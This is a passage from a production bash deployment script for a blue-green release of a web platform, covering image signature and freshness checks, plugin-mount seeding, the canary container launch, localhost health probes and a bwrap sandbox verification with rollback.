    # loud no-SSH beacon on total failure — keeps the OLD container live (downtime-safe).
    if ! pull_image_with_fallback web; then
      final_write_state 1 "image_pull_failed"
      exit 1
    fi

    # #5933 Item 4: cosign-verify the pulled image's signature (WARN mode) and run
    # the VERIFIED DIGEST at every subsequent create/run below (plugin-seed, canary,
    # production) — closes the tag-repoint TOCTOU. WARN never blocks; ENFORCE aborts,
    # keeping the OLD container live (downtime-safe). VERIFIED_REF is always a
    # runnable ref (verified digest, or the tag as a WARN fail-open fallback).
    #
    # #6512: if the pull was rescued by the local-cache reload tier (both registries
    # failed for a same-version reload), LOCAL_CACHE_VERIFIED_REF holds the RUNNING
    # container's image ID — the exact immutable @sha256 bits already live in prod
    # (cosign-checked at its original deploy; no worse than what is already executing).
    # Reuse it directly and SKIP re-verify; the explicit
    # reused_local_reload cosign breadcrumb (verify_result=reused_local_reload) was already emitted inside
    # pull_image_with_fallback (an intentional amendment to the ADR-087 cosign contract,
    # never the warn-mode fail-open).
    #
    # #8609 (plan §3.2 step 2, CTO ruling (e)): GITHUB_APP_KEY_REF is the ref the overlay may hand
    # the App key to. It has exactly ONE source: the stdout of verify_image_signature in THIS run, on
    # rc 0 (the main-pinned identity verified). EMPTY on a WARN fail-open (rc 3), whose digest-shaped
    # ref does not mean "signed", and EMPTY on the local-cache arm: the running image was never
    # re-verified here and may have been promoted under WARN fail-open, so it gets no key
    # (`unverified_image`; after R6 the canary then refuses and the running container keeps
    # serving). Guard 7 row 7.e pins both the single assignment and the cache arm's empty ref.
    GITHUB_APP_KEY_REF=""
    if [[ -n "${LOCAL_CACHE_VERIFIED_REF:-}" ]]; then
      VERIFIED_REF="$LOCAL_CACHE_VERIFIED_REF"
    else
      VERIFY_RC=0
      VERIFIED_REF="$(verify_image_signature "$IMAGE:$TAG")" || VERIFY_RC=$?
      if (( VERIFY_RC == 0 )); then
        GITHUB_APP_KEY_REF="$VERIFIED_REF"
        record_github_app_key_verified_ref "$VERIFIED_REF"
      elif (( VERIFY_RC != 3 )); then
        logger -t "$LOG_TAG" "DEPLOY_ABORT: image signature verify failed (ENFORCE) for $IMAGE:$TAG — keeping previous version"
        final_write_state 1 "cosign_verify_failed"
        exit 1
      fi
    fi

    # #6428: pre-swap freshness — the image about to run must have been BUILT as the requested
    # version. Runs on every VERIFIED_REF arm (the verified digest, the WARN-mode tag fallback, and
    # the local-cache rescue) and
    # before the plugin seed, the canary and the swap, so a stale-but-signed image never serves.
    # Fails closed; the OLD container stays live (downtime-safe, like the ENFORCE abort above).
    if ! verify_image_freshness "$VERIFIED_REF" "$TAG"; then
      logger -t "$LOG_TAG" "DEPLOY_ABORT: image freshness check refused $VERIFIED_REF for $TAG ($FRESHNESS_ABORT_REASON) — keeping previous version"
      final_write_state 1 "$FRESHNESS_ABORT_REASON"
      exit 1
    fi

    # Clean stale canary from previous failed deploy
    { docker stop soleur-web-platform-canary 2>/dev/null || true; }
    { docker rm soleur-web-platform-canary 2>/dev/null || true; }

    # Seed the read-only plugin bind-mount from the new image (#3045).
    # Source of truth: /opt/soleur/plugin in the image (vendored at build time).
    # Must run BEFORE the canary docker run so the canary itself sees populated
    # content on first read — the Layer 3 probe script lives in the same mount.
    #
    # #8743: ONE container-side `docker run -u 0` clears, copies and
    # sentinel-writes INSIDE the image — replacing the former host-side
    # `docker create` + `docker cp` + `docker rm` sequence. `docker cp` untars
    # client-side AS THE INVOKING UID (deploy, 1000), so it can neither delete
    # nor re-chmod entries owned by a foreign uid: a mount tree seeded at birth
    # by cloud-init.yml (root) carrying the image's uid-1001 ownership wedged
    # every subsequent deploy on that host with `fchmodat2` EPERM →
    # plugin_seed_copy_failed. Container-side root makes the seed
    # ownership-agnostic and SELF-HEALING: the first deploy after delivery
    # repairs a wedged mount in place — no host replace, no new privilege
    # surface (deploy is docker-group = documented root-equivalent). `-u 0`
    # overrides the image's `USER soleur`; `--entrypoint /bin/sh` pins the
    # interpreter so a future Dockerfile ENTRYPOINT cannot reinterpret the
    # args. `cp -a` preserves the image's 1001 ownership — now harmless: every
    # later clear+copy is container-side root, and the app container only reads
    # the :ro mount (world-readable). cloud-init.yml keeps its own host-side
    # root `docker cp` seed (birth path, works once, never repaired thereafter
    # — a DIFFERENT contract than this block; the first deploy after a boot
    # rewrites whatever it left).
    # PLUGIN_MOUNT_DIR shape guard (review finding, #8743): the seed below runs
    # `find "$DST" -mindepth 1 -delete` on the bind source AS CONTAINER ROOT, so
    # an env-derived PLUGIN_MOUNT_DIR pointing anywhere else turns the seed into
    # a recursive delete on that host path. Refuse unless it is non-empty,
    # absolute, under /mnt/data/, and basename `soleur` (i.e. ends
    # /plugins/soleur — a trailing slash is tolerated; a `..` segment is not).
    # The discriminating stderr marker is PLUGIN_SEED_MOUNT_UNSAFE; the state
    # reason is plugin_seed_mount_unsafe. Harness opt-out: tests redirect the
    # mount under a mktemp dir, so they set PLUGIN_MOUNT_DIR_ALLOW_UNSAFE=1 —
    # a value production env never carries, same posture as the MOCK_* levers.
    _pmd="${PLUGIN_MOUNT_DIR%/}"
    if [[ "${PLUGIN_MOUNT_DIR_ALLOW_UNSAFE:-0}" != "1" ]] && \
       [[ -z "$_pmd" || "$_pmd" != /mnt/data/* || "$_pmd" != */plugins/soleur || "$_pmd" == *..* ]]; then
      echo "PLUGIN_SEED_MOUNT_UNSAFE: refusing the plugin-mount seed — PLUGIN_MOUNT_DIR='$PLUGIN_MOUNT_DIR' is not under /mnt/data/ ending /plugins/soleur" >&2
      logger -t "$LOG_TAG" "DEPLOY_ABORT: PLUGIN_SEED_MOUNT_UNSAFE PLUGIN_MOUNT_DIR='$PLUGIN_MOUNT_DIR' refused by the seed shape guard"
      final_write_state 1 "plugin_seed_mount_unsafe"
      exit 1
    fi
    echo "Seeding plugin mount from image..."
    # Pre-flight: a prior SIGKILLed deploy may have left this container behind.
    docker rm -f soleur-plugin-seed >/dev/null 2>&1 || true
    # Pre-create the mount dir so the -v bind cannot fail with ENOENT in test
    # harnesses that point PLUGIN_MOUNT_DIR at a tmpdir. In production
    # cloud-init.yml already creates /mnt/data/plugins/soleur — a no-op there.
    mkdir -p "$PLUGIN_MOUNT_DIR"
    # PLUGIN_SEED_PROBE is emitted INSIDE the container BEFORE any mutation on
    # STDERR (>&2 — not stdout): Docker demultiplexes fd 2 to the client's
    # stderr, which journald records at PRIORITY 3 for webhook.service — the
    # one arm (Source 1 include_matches.PRIORITY {3,4}) that admits a
    # ci-deploy.sh-tagged row to Better Stack; stdout lands at PRIORITY 6 and
    # ships nowhere. dst ownership, the .claude-plugin marker's ownership and
    # the mount source are the uid/gid facts that adjudicate the fchmodat2
    # root cause and cannot be read off-box any other
    # way. The .seed-complete sentinel is written LAST inside the container —
    # same atomic-position semantics as before: a killed run leaves it absent
    # and verifyPluginMountOnce still detects a partial copy.
    # The -c script stays a SINGLE physical line: docker-run-tuple.py's census
    # cannot tokenize a quote that spans the run's continuation lines, and a
    # tokenization failure would also mask the site's named exemption.
    if ! docker run --rm --name soleur-plugin-seed -u 0 --entrypoint /bin/sh \
         -v "$PLUGIN_MOUNT_DIR":/plugin-mount \
         -e "SEED_TAG=$TAG" \
         "$VERIFIED_REF" -c 'set -eu; DST=/plugin-mount; echo "PLUGIN_SEED_PROBE dst_owner=$(stat -c %u:%g "$DST" 2>/dev/null || echo unknown) marker=$(stat -c %u:%g "$DST/.claude-plugin" 2>/dev/null || echo absent) findmnt=$(findmnt -no SOURCE "$DST" 2>/dev/null || echo unknown)" >&2; find "$DST" -mindepth 1 -delete; cp -a /opt/soleur/plugin/. "$DST"/; printf "%s\n" "seeded $(date -u +%Y-%m-%dT%H:%M:%SZ) tag=$SEED_TAG" > "$DST/.seed-complete"'; then
      final_write_state 1 "plugin_seed_copy_failed"
      exit 1
    fi

    # Prepare environment (shared between canary and production)
    sudo chown 1001:1001 /mnt/data/workspaces
    # #5934 durable substrate remediation (ADR-081): clear any residual
    # CHARACTER-DEVICE `.git/config.lock` the container filesystem substrate may
    # have left on the persistent /mnt/data/workspaces volume, BEFORE the canary
    # `docker run`. NOTE: the OLD production container is still LIVE here (it is not
    # stopped until the blue-green cutover below), so the volume is NOT quiescent —
    # safety comes from the sweep's `-type c` filter, since a live git writer's lock
    # is always a REGULAR file, never a character device (see the CONCURRENCY SAFETY
    # note in git-lock-chardevice-sweep.sh). The in-sandbox #5912 `atomic_git_config`
    # self-heal is the in-session stopgap; this removes the node at the substrate.
    # `-x`-guarded (inert until infra-config-apply delivers the sweep), `timeout`-
    # bounded (a hang on a `find`/`umount` over the LIVE volume must never freeze the
    # deploy for the whole fleet), and `|| true` (a non-zero exit never blocks a
    # deploy — a failure already shipped a loud SOLEUR_CHARDEV_SWEEP_FAILED marker).
    if [[ -x /usr/local/bin/git-lock-chardevice-sweep.sh ]]; then
      sudo timeout 60 /usr/local/bin/git-lock-chardevice-sweep.sh || true
    fi
    # NOTE (#4886 follow-up): the `.cron` subdir isolation was reverted. A
    # `mkdir -p /mnt/data/workspaces/.cron` in the deploy critical path ENOSPC-
    # fails under `set -e` when the shared volume is already full (the exact
    # state this work targets) — deadlocking the very deploy that delivers the
    # GC. CRON_WORKSPACE_ROOT stays `/workspaces`, so cron-workspace-gc sweeps
    # the SAME path the leaked `soleur-*` clones already live in; the GC's
    # `soleur-` prefix guard (UUID workspace dirs are 36-char hex, never
    # `soleur-*`) is the load-bearing protection, not the subdir. Dedicated-
    # volume isolation is deferred to #4891 (re-eval once the volume is healthy).
    ENV_FILE=$(resolve_env_file)
    # Chain the env-file cleanup with the existing state-writing EXIT trap.
    # Replacing the trap entirely would lose the "unhandled" reason capture.
    # shellcheck disable=SC2064
    # ${_gak_tmp}: the overlay's merge temp file (the shared block names it there while it exists).
    trap 'rc=$?; rm -f "$ENV_FILE" ${_gak_tmp:+"$_gak_tmp"}; if [ "$rc" -ne 0 ] && [ ! -f "${STATE_FILE}.final" ]; then write_state "$rc" "unhandled"; fi; rm -f "${STATE_FILE}.final"; carry_alerts_flush; carry_clean' EXIT

    # #8609 (plan §3.2): overlay the isolated GitHub App key in THIS shell — resolve_env_file runs
    # in a $(…) subshell, so nothing it set would reach deploy state. After the trap above, so the
    # cleanup already covers the file the overlay rewrites.
    GITHUB_APP_KEY_PROBE=not_run
    GAK_OVERLAY_RC=0
    overlay_github_app_key "$ENV_FILE" "$GITHUB_APP_KEY_REF" || GAK_OVERLAY_RC=$?
    if (( GAK_OVERLAY_RC == 1 )); then
      logger -t "$LOG_TAG" "DEPLOY_ABORT: the prd env carries a runtime-hijack variable class (GitHub App key overlay refused) — keeping previous version"
      final_write_state 1 "github_app_key_env_hijack"
      exit 1
    elif (( GAK_OVERLAY_RC != 0 )); then
      logger -t "$LOG_TAG" "DEPLOY_ABORT: the GitHub App key overlay could not rewrite the env-file — keeping previous version"
      final_write_state 1 "github_app_key_merge_failed"
      exit 1
    fi

    # #10136 (ADR-294): resolve the Inngest link ONCE for both app starts. With the flag on, a CA/self-gate failure
    # ends the deploy here and the old container keeps serving; there is no http downgrade. Reason tokens are fixed
    # literals set inside the resolver (final_write_state splices the reason into JSON unquoted).
    INNGEST_LINK_RC=0
    resolve_inngest_link "$ENV_FILE" || INNGEST_LINK_RC=$?
    if (( INNGEST_LINK_RC != 0 )); then
      logger -t "$LOG_TAG" "DEPLOY_ABORT: the Inngest link could not be resolved (${INNGEST_LINK_REASON:-inngest_link_failed}) — keeping previous version"
      final_write_state 1 "${INNGEST_LINK_REASON:-inngest_link_failed}"
      exit 1
    fi

    # #10136: the `-e INNGEST_BASE_URL` / `-e NODE_EXTRA_CA_CERTS` flags below must be the ONLY source of those names (rationale at
    # inngest_link_scrub_env_file). Once per deploy, flag on or off. A scrub fault aborts only a strict (https) deploy, before any
    # container starts, and the old container keeps serving; otherwise it is logged and the deploy continues with the file unchanged, so
    # `action=off`, the flip's revert and any flag-off deploy are never blocked by it (with the flag on it blocks like a resolver fault).
    INNGEST_SCRUB_RC=0
    inngest_link_scrub_env_file "$ENV_FILE" || INNGEST_SCRUB_RC=$?
    if (( INNGEST_SCRUB_RC != 0 )) && (( INNGEST_LINK_CA_STRICT == 1 )); then
      logger -t "$LOG_TAG" "DEPLOY_ABORT: the env-file scrub failed (${INNGEST_LINK_REASON:-inngest_env_scrub_failed}) — keeping previous version"
      final_write_state 1 "${INNGEST_LINK_REASON:-inngest_env_scrub_failed}"
      exit 1
    fi
    INNGEST_LINK_REASON="" # hygiene: a later hunk must not see a stale scrub reason after a non-strict continue

    # #10479: refuse before any container is touched if host :443 is held by something else.
    if ! host_443_preflight; then
      logger -t "$LOG_TAG" "DEPLOY_ABORT: host :443 is not available to the prod container ($HOST_443_REASON) — keeping previous version"
      final_write_state 1 "$HOST_443_REASON"
      exit 1
    fi

    # #12910 round 2 (CTO Q1): the env-file is final (overlay + scrub above). Refuse a deploy whose
    # next prod container could not verify the key the running one verified (host_key_next_check).
    if ! host_key_next_check "$ENV_FILE"; then
      log_host_key "abort reason=key_unverifiable running=${HOST_KEY_RUNNING}"
      final_write_state 1 host_key_unverifiable
      exit 1
    fi

    # #11637 / #13946 (CTO-2 limb 2): non-blocking check for FLAG_CREDENTIAL_BROKER=1 with missing
    # FLAGSMITH_ENVIRONMENT_KEY in $ENV_FILE (wg-dark-launch-deploy-gates; `|| true` is load-bearing).
    broker_mirror_env_check "$ENV_FILE" || true

    # #13365 (R-PR3-CLAUDE-MOUNT): bind disjoint sibling per-container-generation LUKS
    # directories onto /var/lib/soleur/worktrees and /home/soleur/.claude. Distinct canary
    # and prod generation IDs ensure canary rollback or prod-start failure never touches
    # the running production container's generation directory.
    _wt_ts="$(date -u +%Y%m%dT%H%M%SZ)"
    CANARY_WORKTREE_GEN="canary-${_wt_ts}-$$"
    PROD_WORKTREE_GEN="prod-${_wt_ts}-$$"
    CANARY_WORKTREE_DIR="${WORKTREE_HOST_ROOT%/}/${CANARY_WORKTREE_GEN}"
    PROD_WORKTREE_DIR="${WORKTREE_HOST_ROOT%/}/${PROD_WORKTREE_GEN}"
    prepare_worktrees_gen_dir canary "$CANARY_WORKTREE_GEN" || exit 1

    # The container's NODE_OPTIONS is ours alone: the heap cap via `-e NODE_OPTIONS=` below. The
    # #5417 lever (append the cap to an operator-set NODE_OPTIONS from the Doppler env-file) is
    # retired under #8609: the overlay above refuses any prd env carrying a NODE_* name other than
    # NODE_ENV, so such a value can never reach this point. Node flags belong in this composition.
    PROD_NODE_OPTIONS="--max-old-space-size=$PROD_NODE_MAX_OLD_SPACE_MB"
    CANARY_NODE_OPTIONS="--max-old-space-size=$CANARY_NODE_MAX_OLD_SPACE_MB"

    # Session relay (#12167 PR-E): the app container is on the default docker bridge, so the relay cannot bind the host's private
    # IP. Prod PUBLISHES 8443 on that IP (-p "${RELAY_PUBLISH_BIND:-127.0.0.1}:8443:8443": RELAY_PUBLISH_BIND is PROXY_BIND only when the
    # net.ipv4.ip_nonlocal_bind sysctl is 1, else empty = a loopback publish, unreachable by peers) and binds 0.0.0.0 inside (-e SOLEUR_PROXY_BIND=0.0.0.0, SOLEUR_PROXY_PORT=8443). The canary publishes NO 8443 and gets a
    # literal EMPTY bind (the app reports no_bind), so blue/green never collides on the port; it is removed before prod starts.
    # Exec-forward (#9137, CTO T2): the pinned-TLS Inngest step-call receiver publishes 8445 the same way (same RELAY_PUBLISH_BIND
    # semantics — a loopback-degraded publish fails forwarding closed, which T3 accepted) and the prod container self-identifies
    # via -e SOLEUR_HOST_PRIVATE_IP="$PROXY_BIND" (empty on the canary: it serves no step traffic, so a pinned call landing there
    # refuses). lib/docker-run-tuple.py pins all of it. Reboot race: see resolve_publish_ip.
    # Start canary on port 3001 (old container still serving on 80/3000)
    # Custom AppArmor profile: allows mount/umount/pivot_root for bwrap
    # while maintaining Docker's other security restrictions (#1570).
    # tmpfs /tmp (closes #2473): caps overlayfs COW write-amp from ~20 MB
    # pdf-linearize tempfiles and keeps /tmp ephemeral. Post-GIT_ASKPASS
    # migration (git-auth.ts), git no longer writes credential helpers
    # under /tmp — the askpass script lives in $HOME instead.
    docker run -d \
      --name soleur-web-platform-canary \
      --log-driver journald \
      --restart no \
      --memory "$CANARY_MEMORY_CAP" \
      --memory-swap "$CANARY_MEMORY_CAP" \
      --init \
      --security-opt apparmor=soleur-bwrap \
      --security-opt seccomp=/etc/docker/seccomp-profiles/soleur-bwrap.json \
      --tmpfs /tmp:rw,nosuid,nodev,size=256m \
      --ulimit core=0 \
      --env-file "$ENV_FILE" \
      --add-host host.docker.internal:host-gateway \
      -e INNGEST_BASE_URL="$INNGEST_BASE_URL_RESOLVED" \
      -e NODE_EXTRA_CA_CERTS=/etc/soleur/inngest-ca.pem \
      -e CRON_WORKSPACE_ROOT=/workspaces \
      -e SOLEUR_HOST_ID="$HOST_ID" \
      -e SOLEUR_HOST_KEY= \
      -e SOLEUR_PROXY_BIND= \
      -e SOLEUR_HOST_PRIVATE_IP= \
      -e NODE_OPTIONS="$CANARY_NODE_OPTIONS" \
      -v /mnt/data/workspaces:/workspaces \
      -v "${CANARY_WORKTREE_DIR}/worktrees:/var/lib/soleur/worktrees" \
      -v "${CANARY_WORKTREE_DIR}/claude:/home/soleur/.claude" \
      -v /mnt/data/plugins/soleur:/app/shared/plugins/soleur:ro \
      -v /mnt/data/inngest-link/inngest-ca.pem:/etc/soleur/inngest-ca.pem:ro \
      -p 0.0.0.0:3001:3000 \
      "$VERIFIED_REF"

    # Layered canary probe set. Contract:
    #   knowledge-base/engineering/operations/runbooks/canary-probe-set.md
    # The probe scratch files live under CANARY_PROBE_TMPDIR (default /tmp). The override exists so concurrent runs of
    # ci-deploy.test.sh (and a deploy next to one) cannot read each other's files: four fixed /tmp paths shared by every
    # run made canary-health rows flake under load.
    readonly CANARY_HEALTH_HTTP="${CANARY_PROBE_TMPDIR:-/tmp}/canary-health-http"
    readonly CANARY_LOGIN_HTTP="${CANARY_PROBE_TMPDIR:-/tmp}/canary-login-http"
    readonly CANARY_LOGIN_BODY="${CANARY_PROBE_TMPDIR:-/tmp}/canary-login-body.html"
    readonly CANARY_DASH_HTTP="${CANARY_PROBE_TMPDIR:-/tmp}/canary-dash-http"
    readonly CANARY_DASH_BODY="${CANARY_PROBE_TMPDIR:-/tmp}/canary-dash-body.html"
    # Structured marker emitted by `components/error-boundary-view.tsx`.
    # Stable across copy edits — replaces the brittle "An unexpected error
    # occurred" sentinel which only renders when `error.digest` is falsy.
    readonly CANARY_ERROR_BOUNDARY_MARKER='data-error-boundary='
    # CANARY_LAYER_3_SCRIPT is env-overridable so tests can inject a mock.
    # Shipped to /usr/local/bin via terraform_data.deploy_pipeline_fix
    # (existing servers) and cloud-init write_files (fresh servers); the host
    # path mirrors ci-deploy.sh and cat-deploy-state.sh. The previous default
    # under /app/shared/apps/... never resolved because the canary container
    # only mounts /mnt/data/plugins/soleur, not /mnt/data/apps (#3033).
    CANARY_LAYER_3_SCRIPT="${CANARY_LAYER_3_SCRIPT:-/usr/local/bin/canary-bundle-claim-check.sh}"

    rm -f "$CANARY_HEALTH_HTTP" "$CANARY_LOGIN_HTTP" "$CANARY_LOGIN_BODY" \
          "$CANARY_DASH_HTTP" "$CANARY_DASH_BODY"

    echo "Waiting for canary health check..."
    CANARY_HEALTHY=false
    CANARY_FAIL_REASON="canary_health_failed"
    for i in $(seq 1 10); do
      # Probe /health, /login, /dashboard in parallel — caps per-iteration
      # wall-clock to ~max(--max-time) instead of 3× sequentially. The probes
      # have no ordering dependency: each writes to its own files and the
      # post-wait checks are pure reads.
      curl -s --max-time 5 -o /dev/null -w '%{http_code}' \
        http://localhost:3001/health > "$CANARY_HEALTH_HTTP" 2>/dev/null &
      H_PID=$!
      curl -s --max-time 5 -o "$CANARY_LOGIN_BODY" \
        -w '%{http_code}' http://localhost:3001/login > "$CANARY_LOGIN_HTTP" 2>/dev/null &
      L_PID=$!
      curl -s --max-time 5 --max-redirs 0 -o "$CANARY_DASH_BODY" \
        -w '%{http_code}' http://localhost:3001/dashboard > "$CANARY_DASH_HTTP" 2>/dev/null &
      D_PID=$!
      wait "$H_PID" "$L_PID" "$D_PID" 2>/dev/null || true

      HEALTH_HTTP=$(cat "$CANARY_HEALTH_HTTP" 2>/dev/null || echo "000")
      if [[ "$HEALTH_HTTP" != "200" ]]; then
        CANARY_FAIL_REASON="canary_health_failed"
        sleep 3
        continue
      fi
      LOGIN_HTTP=$(cat "$CANARY_LOGIN_HTTP" 2>/dev/null || echo "000")
      if [[ "$LOGIN_HTTP" != "200" ]] || [[ ! -s "$CANARY_LOGIN_BODY" ]]; then
        CANARY_FAIL_REASON="canary_login_failed"
        sleep 3
        continue
      fi
      DASH_HTTP=$(cat "$CANARY_DASH_HTTP" 2>/dev/null || echo "000")
      if [[ ! "$DASH_HTTP" =~ ^(200|302|307)$ ]]; then
        CANARY_FAIL_REASON="canary_dashboard_5xx"
        sleep 3
        continue
      fi
      # Body-content rejection — server-component throws render the error
      # boundary into SSR HTML. The structured marker survives copy changes.
      if grep -qF "$CANARY_ERROR_BOUNDARY_MARKER" "$CANARY_LOGIN_BODY" 2>/dev/null \
        || grep -qF "$CANARY_ERROR_BOUNDARY_MARKER" "$CANARY_DASH_BODY" 2>/dev/null; then
        CANARY_FAIL_REASON="canary_error_boundary"
        sleep 3
        continue
      fi
      # Layer 3 — inlined-JWT bundle assertion. Catches client-only validator
      # throws that SSR HTML probing cannot detect (the #3007 regression class).
      # Shipped to /usr/local/bin via terraform_data.deploy_pipeline_fix and
      # cloud-init.write_files (#3033). Absence is a warning, not a hard fail
      # (canary host may predate the script ship).
      #
      # The script's stderr carries refined failure-reason strings
      # (canary_layer3_login_fetch_failed / canary_layer3_no_chunks /
      # canary_layer3_no_jwt / canary_layer3_jwt_decode_failed /
      # canary_layer3_jwt_claims). Pipe through `logger` so operators can
      # triage via `journalctl -u webhook -t ci-deploy | grep canary_layer3_`.
      # `set +o pipefail` is load-bearing — without it, the script-side fail
      # would propagate through the pipe and `set -euo` would abort ci-deploy
      # before the rc check runs. ${PIPESTATUS[0]} is the script's rc
      # regardless of logger's outcome.
      # CANARY_FAIL_REASON stays mapped to the umbrella "canary_layer3_jwt_claims"
      # for log-stability: the deploy-status workflow at
      # .github/workflows/web-platform-release.yml line 274 surfaces this string
      # via `::error::` and the umbrella keeps that line stable across deploys.
      # The `*)` catch-all in that workflow accepts any non-zero reason, so
      # the umbrella is for human-log stability, not a parser contract.
      # Granular reasons (canary_layer3_no_chunks / _no_jwt / _decode_failed /
      # _login_fetch_failed) are surfaced via journalctl through `logger -t`
      # for SSH-time triage. See #3033 follow-ups for promoting granular
      # reasons into the state file's reason field directly.
      if [[ -x "$CANARY_LAYER_3_SCRIPT" ]]; then
        set +o pipefail
        "$CANARY_LAYER_3_SCRIPT" http://localhost:3001 2>&1 | logger -t "$LOG_TAG" -p user.warning
        layer3_rc=${PIPESTATUS[0]}
        set -o pipefail
        if [[ "$layer3_rc" -ne 0 ]]; then
          CANARY_FAIL_REASON="canary_layer3_jwt_claims"
          sleep 3
          continue
        fi
      fi
      CANARY_HEALTHY=true
      echo " Canary OK (health/login/dashboard probes passed)"
      break
    done

    # Verify bwrap sandbox works inside canary (#1557).
    # If bwrap fails, the OS-level sandbox (Layer 1) is non-functional.
    #
    # NOTE: a prior change (#4932) added --unshare-user --proc /proc here to
    # mirror the cron Bash sandbox's userns+/proc path. It was reverted — that
    # synthetic invocation failed in the canary even with the host userns sysctl
    # correctly asserted (verified: the apply set the sysctl at 14:30:31, the
    # probe still failed at 14:38:43), so it does NOT track the real cron
    # capability and instead rolled back EVERY web-platform deploy. The userns
    # drift it was meant to catch is now PREVENTED at the source by the
    # boot-persistent bwrap-userns-sysctl.service unit + fresh-host trigger in
    # server.tf. A faithful, non-blocking userns/proc canary check (matched to
    # the actual claude bwrap invocation, validated against the host) is a
    # follow-up — it must not gate deploys until proven to pass on a healthy host.
    if [[ "$CANARY_HEALTHY" == "true" ]]; then
      echo "Verifying bwrap sandbox..."
      # #8016: the probe must report its own diagnosis.
      #
      # Until now the `2>&1` below sat inside an `if !`, so the probe's stderr was merged into
      # THIS SCRIPT's stdout and never reached the dedicated `ci-deploy` journald tag. The
      # 2026-09-09 v0.264.6 rollback therefore emitted one bare line naming no cause and no
      # exit code.
      #
      # NOTE, because the obvious version of that sentence is FALSE and was measured false:
      # this script's stdout is NOT dark. `ci-deploy` runs under adnanh/webhook with `-verbose`,
      # which captures the hook command's combined output and re-logs it, and `vector.toml`
      # allowlists SYSLOG_IDENTIFIER="webhook" alongside "ci-deploy". Verified in production --
      # `Verifying bwrap sandbox...` (a plain `echo` a few lines up) is queryable in Better Stack
      # under the webhook tag. Two consequences, and both matter:
      #   1. anything printed here egresses off-box, so the re-emit below MUST be sanitized;
      #   2. the reason for the dedicated `logger` line is latency and structure, not darkness --
      #      webhook buffers until the child exits, so its copy surfaces late, untagged, and
      #      inside a request-id blob rather than as a greppable k=v record.
      #
      # `VAR="$(cmd)" || RC=$?` is the ONLY form that preserves the exit code. The intuitive
      # `if ! VAR=$(cmd); then` detects the failure but `!` CONSUMES the status, so `$?` inside
      # the branch reads 0 -- measured.
      #
      # BWRAP_RC now GATES THE ROLLBACK, so its correctness is a safety property and not just a
      # diagnostic one. Reverting this capture to the `if !` form makes BWRAP_RC read 0 on a
      # FAILING probe, the `(( BWRAP_RC != 0 ))` branch below never fires, and the gate stops
      # gating -- it would fail OPEN and ship a broken sandbox to production. Measured under
      # mutation: that revert emits ZERO rollback lines. Do not "simplify" it back. The exit code is the deciding datum for every root-cause
      # hypothesis (1 = bwrap's own failure or "no such container"; 126/127 = could not exec;
      # 128+n = signalled, which is what a process that prints nothing looks like), so losing it
      # would leave the message alone -- and the message was EMPTY both times this fired.
      #
      # The bwrap argv rule, both directions. ADDING flags that diverge from the real SDK argv
      # (--unshare-user --proc /proc, see the NOTE block above) rolled back every web-platform
      # deploy. --die-with-parent is deliberately ABSENT: under `docker exec` the process is a
      # child of the short-lived runc exec parent, and the PR_SET_PDEATHSIG(SIGKILL) that flag
      # arms races that parent's exit, SIGKILLing a healthy bwrap at startup (rc=137, empty
      # stderr, container still running -- #8016). The faithful canary keeps the SDK argv,
      # flag included, from a long-lived node parent. Measurements and the repro loop:
      # knowledge-base/project/learnings/bug-fixes/2026-10-01-docker-exec-pdeathsig-race-sigkills-bwrap-probe.md
      # ci-deploy.test.sh Guard 2 pins the exact probe argv; Guard 1 is a lexical tripwire on the flag.
      BWRAP_RC=0
      BWRAP_T0="$(_now_ms)"
      BWRAP_ERR="$(docker exec soleur-web-platform-canary bwrap --new-session --dev /dev --unshare-pid --bind / / -- true 2>&1)" || BWRAP_RC=$?
      BWRAP_T1="$(_now_ms)"
      # Guarded, not `$(( $(_now_ms) - BWRAP_T0 ))`. Two reasons, measured separately:
      #   - a non-numeric operand is NOT fatal here (bash reads `unknown` or `` as a name that
      #     expands to 0), so the unguarded form silently emits a garbage 13-digit `ms`
      #     alongside a real rc -- a wrong number that reads as a measurement;
      #   - `_now_ms` is the only place a `10#` base prefix appears, and THAT form IS fatal on
      #     a non-digit -- which is why it validates before arithmetic and never reaches here.
      # Either way the timing instrument sits BETWEEN the rc capture and the rollback branch,
      # and must never be able to kill or corrupt the gate it is timing.
      if [[ "$BWRAP_T0" =~ ^[0-9]+$ && "$BWRAP_T1" =~ ^[0-9]+$ ]]; then
        BWRAP_MS=$(( BWRAP_T1 - BWRAP_T0 ))
      else
        BWRAP_MS="unknown"
      fi
      BWRAP_CSTATE="$(docker inspect -f '{{.State.Status}}' soleur-web-platform-canary 2>/dev/null || true)"
      BWRAP_CSTATE="${BWRAP_CSTATE:-unknown}"
      # Sanitize ONCE, up front: both sinks below egress to Better Stack.
      BWRAP_ERR_SAN="$(_cred_err_tail "$BWRAP_ERR")"
      # Re-emit on BOTH paths, before the branch. The probe usually passes, and a
      # PASS that still wrote to stderr is the early signal that precedes the next rollback --
      # the old form surfaced that only incidentally, via the same 2>&1 that destroyed it on
      # failure. Moving this into the failure arm would silently swallow it again.
      if [[ -n "$BWRAP_ERR_SAN" ]]; then printf '%s\n' "$BWRAP_ERR_SAN"; fi
      if (( BWRAP_RC != 0 )); then
        echo "Canary sandbox check failed, rolling back..."
        # err_chars is the PRE-sanitization length on purpose, and it is an APPROXIMATE
        # truncation discriminator, not an exact one: redaction changes length in both
        # directions (a 12-char value grows to a `<redacted:NAME>` marker; a 64-hex key
        # shrinks to one), so a raw length under 200 can still be truncated after
        # substitution, and one over 200 can fit. Read it as "how much did bwrap say", and
        # treat bwrap_err as possibly truncated whenever err_chars is anywhere near the clamp.
        # Computing it from the sanitized value instead would report 200 beside a 200-char
        # field and make truncation permanently undetectable.
        # bwrap_err is free text and is therefore LAST on the line by construction (ADR-115
        # trusted region): consumers anchor on bwrap_err="[^"]*"$ and must never substring-match
        # k=v tokens across the line. `:-` is correct here -- an empty value MUST become the
        # sentinel, because "bwrap failed silently" and "we discarded the message" are otherwise
        # indistinguishable, and that distinction is the diagnosis.
        # `|| printf` and not a bare call: `logger` is a bare command under `set -e`, so if the
        # journald socket is unavailable the script dies HERE and the three statements below --
        # the canary teardown and final_write_state -- never run, turning a clean rollback into
        # reason=unhandled with the canary still up. The fallback keeps the record on the
        # webhook leg rather than losing it.
        BWRAP_LINE="DEPLOY_ROLLBACK: bwrap sandbox non-functional in $IMAGE:$TAG rc=$BWRAP_RC ms=$BWRAP_MS cstate=$BWRAP_CSTATE err_chars=${#BWRAP_ERR} bwrap_err=\"${BWRAP_ERR_SAN:-<empty>}\""
        logger -t "$LOG_TAG" "$BWRAP_LINE" || printf '%s\n' "$BWRAP_LINE"
        # #9871: record WHY, while the failing container is still up. Bounded, read-only, `|| true`
